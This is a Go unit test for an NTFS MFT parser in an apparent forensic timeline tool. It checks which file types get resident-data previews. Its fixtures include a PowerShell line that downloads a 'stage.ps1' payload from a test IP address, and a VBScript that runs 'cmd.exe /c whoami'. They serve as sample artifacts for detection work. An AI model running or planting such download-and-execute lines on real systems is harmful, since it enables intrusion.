package mft_test

import (
	"context"
	"strings"
	"testing"
	"unicode/utf16"
	"unicode/utf8"

	"tracefall/internal/model"
	"tracefall/internal/ntfs/mftgen"
	"tracefall/internal/parsers"
	"tracefall/internal/parsers/mft"
)

func encodeUTF16LEBytes(s string, bom bool) []byte {
	var out []byte
	if bom {
		out = append(out, 0xFF, 0xFE)
	}
	for _, u := range utf16.Encode([]rune(s)) {
		out = append(out, byte(u), byte(u>>8))
	}
	return out
}

func TestResidentDataPreview_URL_PS1_VBS_AndBinaryExclusion(t *testing.T) {
	urlContent := "[InternetShortcut]\r\nURL=https://files.example.com/share/doc.html\r\nIconIndex=0\r\n"
	ps1Content := "Invoke-WebRequest -Uri http://198.51.100.10/stage.ps1 -OutFile C:\\Temp\\s.ps1\r\n"
	vbsContent := "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"cmd.exe /c whoami\", 0\n"
	exePrintable := "MZthis is an executable extension and must never emit preview"
	txtBinary := []byte{0x00, 0x01, 0x02, 0x03, 0x7F, 0x80, 0xFF, 0xFE, 0x00, 0x05, 0x06, 'A', 'B'}
	// 600-byte printable .ini crosses the 512-byte MFT sector boundary (verifying USA fixup restoration and 512-char cap).
	longINI := strings.Repeat("key=value12345 ", 40) // 600 bytes

	data := table(
		mftgen.File{
			RecordNumber: 64, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "shortcut.url", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: []byte(urlContent),
		},
		mftgen.File{
			RecordNumber: 65, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "deploy.ps1", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: encodeUTF16LEBytes(ps1Content, true),
		},
		mftgen.File{
			RecordNumber: 66, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "runner.vbs", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: encodeUTF16LEBytes(vbsContent, false),
		},
		mftgen.File{
			RecordNumber: 67, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "binary.exe", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: []byte(exePrintable),
		},
		mftgen.File{
			RecordNumber: 68, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "opaque.txt", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: txtBinary,
		},
		mftgen.File{
			RecordNumber: 69, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:        []mftgen.Name{{Name: "large.ini", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			ResidentData: []byte(longINI),
		},
		mftgen.File{
			RecordNumber: 70, SequenceNumber: 1, InUse: true, HardLinks: 1, SI: si(),
			Names:           []mftgen.Name{{Name: "nonres.ps1", Namespace: mftgen.NamespaceWin32, ParentRef: 40, ParentSeq: 1}},
			NonResidentData: &mftgen.NonResident{AllocatedSize: 4096, RealSize: 2048, InitializedSize: 2048},
		},
	)

	mftPath := write(t, data)

	checkEvents := func(t *testing.T, label string, events []model.Event) {
		t.Helper()
		byFileAndType := map[string]map[string]model.Event{}
		for _, e := range events {
			fn := e.Extra["file_name"]
			if byFileAndType[fn] == nil {
				byFileAndType[fn] = map[string]model.Event{}
			}
			byFileAndType[fn][e.EventType] = e
		}

		// 1. .url: emitted on created + modified ONLY, never on changed/accessed
		wantURL := `[InternetShortcut] URL=https://files.example.com/share/doc.html IconIndex=0`
		for _, typ := range []string{model.EventFilesystemCreated, model.EventFilesystemModified} {
			got := byFileAndType["shortcut.url"][typ].Extra["resident_data_preview"]
			if got != wantURL {
				t.Errorf("%s shortcut.url %s preview = %q, want %q", label, typ, got, wantURL)
			}
		}
		for _, typ := range []string{model.EventFilesystemChanged, model.EventFilesystemAccessed} {
			if got := byFileAndType["shortcut.url"][typ].Extra["resident_data_preview"]; got != "" {
				t.Errorf("%s shortcut.url %s must NOT carry resident_data_preview, got %q", label, typ, got)
			}
		}

		// 2. .ps1 (UTF-16LE with BOM)
		wantPS1 := `Invoke-WebRequest -Uri http://198.51.100.10/stage.ps1 -OutFile C:\Temp\s.ps1`
		for _, typ := range []string{model.EventFilesystemCreated, model.EventFilesystemModified} {
			got := byFileAndType["deploy.ps1"][typ].Extra["resident_data_preview"]
			if got != wantPS1 {
				t.Errorf("%s deploy.ps1 %s preview = %q, want %q", label, typ, got, wantPS1)
			}
		}

		// 3. .vbs (BOM-less UTF-16LE wide text)
		wantVBS := `Set sh = CreateObject("WScript.Shell") sh.Run "cmd.exe /c whoami", 0`
		for _, typ := range []string{model.EventFilesystemCreated, model.EventFilesystemModified} {
			got := byFileAndType["runner.vbs"][typ].Extra["resident_data_preview"]
			if got != wantVBS {
				t.Errorf("%s runner.vbs %s preview = %q, want %q", label, typ, got, wantVBS)
			}
		}

		// 4. .exe binary extension: never emitted
		for typ, ev := range byFileAndType["binary.exe"] {
			if got := ev.Extra["resident_data_preview"]; got != "" {
				t.Errorf("%s binary.exe %s must NOT emit resident_data_preview, got %q", label, typ, got)
			}
		}

		// 5. Low-printability binary disguised as .txt: never emitted
		for typ, ev := range byFileAndType["opaque.txt"] {
			if got := ev.Extra["resident_data_preview"]; got != "" {
				t.Errorf("%s opaque.txt %s must NOT emit resident_data_preview, got %q", label, typ, got)
			}
		}

		// 6. Long .ini truncated to <= 512 chars and USA fixups preserved clean text
		gotINI := byFileAndType["large.ini"][model.EventFilesystemCreated].Extra["resident_data_preview"]
		if gotINI == "" {
			t.Errorf("%s large.ini created missing resident_data_preview", label)
		} else {
			if rc := utf8.RuneCountInString(gotINI); rc > 512 {
				t.Errorf("%s large.ini preview rune count = %d, want <= 512", label, rc)
			}
			if !strings.HasPrefix(gotINI, "key=value12345 key=value12345") {
				t.Errorf("%s large.ini preview corrupted: %q", label, gotINI[:40])
			}
		}

		// 7. Non-resident .ps1: never emitted
		for typ, ev := range byFileAndType["nonres.ps1"] {
			if got := ev.Extra["resident_data_preview"]; got != "" {
				t.Errorf("%s nonres.ps1 %s must NOT emit resident_data_preview, got %q", label, typ, got)
			}
		}
	}

	// Verify legacy Parse
	res, err := mft.New().Parse(mftPath)
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	checkEvents(t, "Parse", res.Events)

	// Verify streaming ParseStream
	var streamed []model.Event
	_, err = mft.New().ParseStream(context.Background(), mftPath, parsers.ParseContext{}, func(batch parsers.ParseResult) error {
		streamed = append(streamed, batch.Events...)
		return nil
	})
	if err != nil {
		t.Fatalf("ParseStream: %v", err)
	}
	checkEvents(t, "ParseStream", streamed)
}
